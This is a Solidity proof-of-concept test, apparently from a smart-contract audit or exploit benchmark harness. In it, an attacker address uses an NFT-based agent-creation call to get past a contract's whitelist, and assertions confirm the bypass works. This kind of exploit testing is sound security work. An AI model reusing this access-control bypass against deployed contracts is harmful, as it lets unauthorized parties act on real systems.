// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        uint256 tokenId = 1;

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 req = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req != bytes32(0), "agent not created");
        assertFalse(blueprint.isWhitelistUser(attacker), "whitelist changed");
    }
}
